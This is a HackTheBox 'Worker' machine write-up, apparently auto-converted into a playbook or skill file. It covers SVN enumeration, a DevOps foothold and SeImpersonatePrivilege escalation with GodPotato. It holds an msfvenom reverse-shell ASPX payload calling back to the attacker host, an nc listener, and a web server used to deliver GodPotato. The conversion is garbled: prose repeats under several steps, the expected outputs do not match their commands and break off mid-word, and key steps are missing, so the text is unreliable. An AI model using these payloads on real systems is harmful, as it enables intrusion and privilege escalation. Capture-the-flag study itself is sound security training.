---
id: challenge-worker-5d30d6
name: Worker
description: Welcome to my another writeup! In this HackTheBox Worker machine, you'll learn: Retrieving sensitive information from Apache Subversion (SVN) repository, exploiting CI/CD pipeline in Azure DevOps Server, privilege escalation via abusing SeImpersonatePrivilege with GodPotato, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆
category: web
triggers: [worker, general, unknown]
tools: [nmap, curl, netcat, python, file, radare2, git, evil-winrm, dig]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-832b4b40c815
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Worker

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-832b4b40c815.json` (`TECH-423FD8ED8E0C5105`)
**Source validation:** `imported`

## When to use

- Worker
- general
- Unknown

## Steps

### 1. Service Enumeration

Create 2 environment variables for future use: As usual, scan the machine for open ports via rustscan and nmap! Rustscan: nmap UDP port scan: According to rustscan and nmap result, the target machine has 3 port are opened:

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|18:37:40(HKT)]
└> export RHOSTS={target_ip}
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|18:37:42(HKT)]
└> export LHOST=`ifconfig tun0 | grep -E 'inet [0-9]+\.[0-9]+\.[0-9]+\.[0-9]' | cut -d' ' -f10`
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|18:37:54(HKT)] └> mkdir scanning; rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -Pn -oN scanning/rustscan.txt [...] Open {target_ip}:80 Open {target_ip}:3690 Open {target_ip}:5985 [...] PORT STATE SERVICE REASON VERSION 80/tcp open http syn-ack Microsoft IIS httpd 10.0 |_http-server-header: Microsoft-IIS/10.0 | http-methods: | Supported Methods: OPTIONS TRACE GET HEAD POST |_ Potentially risky methods: TRACE |_

### 2. HTTP on TCP port 80

Adding a new host to /etc/hosts: Home page: A default IIS web page.

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|18:38:37(HKT)]
└> echo "$RHOSTS worker.htb" | sudo tee -a /etc/hosts
{target_ip} worker.htb
```

### 3. Apache Subversion on TCP port 3690

According to Apache Subversion official website, Subversion is an open source version control system. Which is a version control software like Git. Also, according to HackTricks, we can enumerate or even download the entire repository: In the latest revision, there's a directory called dimension.worker.htb, and a file move.txt. View revision logs: Download the repository: moved.txt: Hmm... Based on the output of svn log, we can go back to the previous commit (revision): Nothing in revision 1, on

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|18:43:35(HKT)]
└> svn ls svn://$RHOSTS
dimension.worker.htb/
moved.txt
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|18:46:44(HKT)] └> svn checkout svn://{target_ip} A dimension.worker.htb A dimension.worker.htb/LICENSE.txt A dimension.worker.htb/README.txt [...] A dimension.worker.htb/index.html A moved.txt Checked out revision 5. ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|18:46:48(HKT)] └> ls -lah total 24K drwxr-xr-x 5 siunam nam 4.0K Aug 5 18:46 . drwxr-xr-x 19 siunam nam 4.0K Aug 4 18:42 .. drwxr-xr-x 4 siunam nam 4.0K Aug 5 18:46 di

### 4. Apache Subversion on TCP port 3690 (command 2)

According to Apache Subversion official website, Subversion is an open source version control system. Which is a version control software like Git. Also, according to HackTricks, we can enumerate or even download the entire repository: In the latest revision, there's a directory called dimension.worker.htb, and a file move.txt. View revision logs: Download the repository: moved.txt: Hmm... Based on the output of svn log, we can go back to the previous commit (revision): Nothing in revision 1, on

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|18:44:51(HKT)]
└> svn log svn://$RHOSTS
------------------------------------------------------------------------
r5 | nathen | 2020-06-20 21:52:00 +0800 (Sat, 20 Jun 2020) | 1 line

Added note that repo has been migrated
------------------------------------------------------------------------
r4 | nathen | 2020-06-20 21:50:20 +0800 (Sat, 20 Jun 2020) | 1 line

Moving this repo to our new devops server which will handle the deployment for us
------------------------------------------------------------------------
r3 | nathen | 2020-06-20 21:46:19 +0800 (Sat, 20 Jun 2020) | 1 line

-
------------------------------------------------------------------------
r2 | nathen | 2020-06-20 21:45:16 +0800 (Sat, 20 Jun 2020) | 1 line

Added deployment script
------------------------------------------------------------------------
r1 | nathen | 2020-06-20 21:43:43 +0800 (Sat, 20 Jun 2020) | 1 line

First version
------------------------------------------------------------------------
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|18:46:44(HKT)] └> svn checkout svn://{target_ip} A dimension.worker.htb A dimension.worker.htb/LICENSE.txt A dimension.worker.htb/README.txt [...] A dimension.worker.htb/index.html A moved.txt Checked out revision 5. ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|18:46:48(HKT)] └> ls -lah total 24K drwxr-xr-x 5 siunam nam 4.0K Aug 5 18:46 . drwxr-xr-x 19 siunam nam 4.0K Aug 4 18:42 .. drwxr-xr-x 4 siunam nam 4.0K Aug 5 18:46 di

### 5. Apache Subversion on TCP port 3690 (command 3)

According to Apache Subversion official website, Subversion is an open source version control system. Which is a version control software like Git. Also, according to HackTricks, we can enumerate or even download the entire repository: In the latest revision, there's a directory called dimension.worker.htb, and a file move.txt. View revision logs: Download the repository: moved.txt: Hmm... Based on the output of svn log, we can go back to the previous commit (revision): Nothing in revision 1, on

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|18:47:10(HKT)]
└> cat moved.txt
This repository has been migrated and will no longer be maintaned here.
You can find the latest version at: http://devops.worker.htb

// The Worker team :)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|18:46:44(HKT)] └> svn checkout svn://{target_ip} A dimension.worker.htb A dimension.worker.htb/LICENSE.txt A dimension.worker.htb/README.txt [...] A dimension.worker.htb/index.html A moved.txt Checked out revision 5. ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|18:46:48(HKT)] └> ls -lah total 24K drwxr-xr-x 5 siunam nam 4.0K Aug 5 18:46 . drwxr-xr-x 19 siunam nam 4.0K Aug 4 18:42 .. drwxr-xr-x 4 siunam nam 4.0K Aug 5 18:46 di

### 6. Initial Foothold

In "Repos", we can use the drop-down menu to select different repositories: We can choose whatever we want, let's say "dimension" repository: Now we're in the dimension repository! In the index.html HTML file, we can see there are different subdomains: Those also matches all the repository names!! Let's add all repository names to /etc/hosts: After further inspection in those repositories, nothing weird, all of them are HTML templates. Hmm... What can we do in order to gain initial foothold... I

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|20:37:28(HKT)]
└> sudo nano /etc/hosts
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|20:39:01(HKT)]
└> tail -n 1 /etc/hosts
{target_ip} worker.htb devops.worker.htb alpha.worker.htb cartoon.worker.htb dimension.worker.htb lens.worker.htb solid-state.worker.htb spectral.worker.htb story.worker.htb twenty.worker.htb
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|21:41:53(HKT)] └> msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=443 -f aspx -o revshell_stageless_initial.aspx [-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload [-] No arch selected, selecting arch: x64 from the payload No encoder specified, outputting raw payload Payload size: 460 bytes Final size of aspx file: 3422 bytes Saved as: revshell_stageless_initial.aspx ┌[siunam♥Mercury]-(~/ct

### 7. Initial Foothold (command 2)

In "Repos", we can use the drop-down menu to select different repositories: We can choose whatever we want, let's say "dimension" repository: Now we're in the dimension repository! In the index.html HTML file, we can see there are different subdomains: Those also matches all the repository names!! Let's add all repository names to /etc/hosts: After further inspection in those repositories, nothing weird, all of them are HTML templates. Hmm... What can we do in order to gain initial foothold... I

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|21:00:18(HKT)]
└> curl http://spectral.worker.htb/bawagwrg.txt
awdfnajwdgnonfbonaokbn ejofboabnfoaobf
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|21:41:53(HKT)] └> msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=443 -f aspx -o revshell_stageless_initial.aspx [-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload [-] No arch selected, selecting arch: x64 from the payload No encoder specified, outputting raw payload Payload size: 460 bytes Final size of aspx file: 3422 bytes Saved as: revshell_stageless_initial.aspx ┌[siunam♥Mercury]-(~/ct

### 8. Initial Foothold (command 3)

In "Repos", we can use the drop-down menu to select different repositories: We can choose whatever we want, let's say "dimension" repository: Now we're in the dimension repository! In the index.html HTML file, we can see there are different subdomains: Those also matches all the repository names!! Let's add all repository names to /etc/hosts: After further inspection in those repositories, nothing weird, all of them are HTML templates. Hmm... What can we do in order to gain initial foothold... I

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|21:42:10(HKT)]
└> rlwrap -cAr nc -lvnp 443
listening on [any] 443 ...
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|21:41:53(HKT)] └> msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=443 -f aspx -o revshell_stageless_initial.aspx [-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload [-] No arch selected, selecting arch: x64 from the payload No encoder specified, outputting raw payload Payload size: 460 bytes Final size of aspx file: 3422 bytes Saved as: revshell_stageless_initial.aspx ┌[siunam♥Mercury]-(~/ct

### 9. IIS APPPOOL\\DEFAULTAPPPOOL to NT AUTHORITY\\SYSTEM

System information: Windows version : Windows Server 2019 Build 17763 Local users: We got tons of local users... Members of Administrators local group: Only user Administrator is a member of Administrators local group. Now, since iis apppool\\defaultapppool is a service account (IIS), by default, it should have a privilege called SeImpersonatePrivilege. According to https://juggernaut-sec.com/seimpersonateprivilege/, an account that has the SeImpersonate privilege enabled has the ability to impe

```bash
c:\windows\system32\inetsrv>net localgroup Administrators
Alias name     Administrators
Comment        Administrators have complete and unrestricted access to the computer/domain

Members

-------------------------------------------------------------------------------
Administrator
```

**Expected:** c:\windows\system32\inetsrv>systeminfo Host Name: WORKER OS Name: Microsoft Windows Server 2019 Standard OS Version: 10.0.17763 N/A Build 17763 [...] System Type: x64-based PC [...] ... c:\windows\system32\inetsrv>net user [...] ------------------------------------------------------------------------------- aaralf abrall aceals adaama Administrator aidang ainann alaann aleapp alearb alearm aliart aliaru alkash alpast alyath alyath1 amaauc amaave amaayr ancbal [...] vicmil vicmof vicmon wilnee wi

### 10. IIS APPPOOL\\DEFAULTAPPPOOL to NT AUTHORITY\\SYSTEM (command 2)

System information: Windows version : Windows Server 2019 Build 17763 Local users: We got tons of local users... Members of Administrators local group: Only user Administrator is a member of Administrators local group. Now, since iis apppool\\defaultapppool is a service account (IIS), by default, it should have a privilege called SeImpersonatePrivilege. According to https://juggernaut-sec.com/seimpersonateprivilege/, an account that has the SeImpersonate privilege enabled has the ability to impe

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|21:55:03(HKT)]
└> file /opt/GodPotato/GodPotato-NET4.exe
/opt/GodPotato/GodPotato-NET4.exe: PE32 executable (console) Intel 80386 Mono/.Net assembly, for MS Windows, 3 sections
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Worker)-[2023.08.05|21:55:16(HKT)]
└> python3 -m http.server -d /opt/GodPotato 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** c:\windows\system32\inetsrv>systeminfo Host Name: WORKER OS Name: Microsoft Windows Server 2019 Standard OS Version: 10.0.17763 N/A Build 17763 [...] System Type: x64-based PC [...] ... c:\windows\system32\inetsrv>net user [...] ------------------------------------------------------------------------------- aaralf abrall aceals adaama Administrator aidang ainann alaann aleapp alearb alearm aliart aliaru alkash alpast alyath alyath1 amaauc amaave amaayr ancbal [...] vicmil vicmof vicmon wilnee wi

### 11. IIS APPPOOL\\DEFAULTAPPPOOL to NT AUTHORITY\\SYSTEM (command 3)

System information: Windows version : Windows Server 2019 Build 17763 Local users: We got tons of local users... Members of Administrators local group: Only user Administrator is a member of Administrators local group. Now, since iis apppool\\defaultapppool is a service account (IIS), by default, it should have a privilege called SeImpersonatePrivilege. According to https://juggernaut-sec.com/seimpersonateprivilege/, an account that has the SeImpersonate privilege enabled has the ability to impe

```bash
C:\Windows\Temp\GodPotato.exe
Exception:Required Parameter cmd

    FFFFF                   FFF  FFFFFFF
   FFFFFFF                  FFF  FFFFFFFF
  FFF  FFFF                 FFF  FFF   FFF             FFF                  FFF
  FFF   FFF                 FFF  FFF   FFF             FFF                  FFF
  FFF   FFF                 FFF  FFF   FFF             FFF                  FFF
 FFFF        FFFFFFF   FFFFFFFF  FFF   FFF  FFFFFFF  FFFFFFFFF   FFFFFF  FFFFFFFFF    FFFFFF
 FFFF       FFFF FFFF  FFF FFFF  FFF  FFFF FFFF FFFF   FFF      FFF  FFF    FFF      FFF FFFF
 FFFF FFFFF FFF   FFF FFF   FFF  FFFFFFFF  FFF   FFF   FFF      F    FFF    FFF     FFF   FFF
 FFFF   FFF FFF   FFFFFFF   FFF  FFF      FFFF   FFF   FFF         FFFFF    FFF     FFF   FFFF
 FFFF   FFF FFF   FFFFFFF   FFF  FFF      FFFF   FFF   FFF      FFFFFFFF    FFF     FFF   FFFF
  FFF   FFF FFF   FFF FFF   FFF  FFF       FFF   FFF   FFF     FFFF  FFF    FFF     FFF   FFFF
  FFFF FFFF FFFF  FFF FFFF  FFF  FFF       FFF  FFFF   FFF     FFFF  FFF    FFF     FFFF  FFF
   FFFFFFFF  FFFFFFF   FFFFFFFF  FFF        FFFFFFF     FFFFFF  FFFFFFFF    FFFFFFF  FFFFFFF
    FFFFFFF   FFFFF     FFFFFFF  FFF         FFFFF       FFFFF   FFFFFFFF     FFFF     FFFF

Arguments:

	-cmd Required:True CommandLine (default cmd /c whoami)

Example:

GodPotato -cmd "cmd /c whoami"
GodPotato -cmd "cmd /c whoami"
```

**Expected:** c:\windows\system32\inetsrv>systeminfo Host Name: WORKER OS Name: Microsoft Windows Server 2019 Standard OS Version: 10.0.17763 N/A Build 17763 [...] System Type: x64-based PC [...] ... c:\windows\system32\inetsrv>net user [...] ------------------------------------------------------------------------------- aaralf abrall aceals adaama Administrator aidang ainann alaann aleapp alearb alearm aliart aliaru alkash alpast alyath alyath1 amaauc amaave amaayr ancbal [...] vicmil vicmof vicmon wilnee wi

### 12. Rooted

root.txt:

**Expected:** PS C:\Users\Administrator\Desktop> type root.txt {Redacted}

## Placeholders to review

`HKT`, `RHOSTS`, `LHOST`, `NET4`, `PE32`, `FFFFF`, `FFF`, `FFFFFFF`, `FFFFFFFF`, `FFFF`, `FFFFFFFFF`, `FFFFFF`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
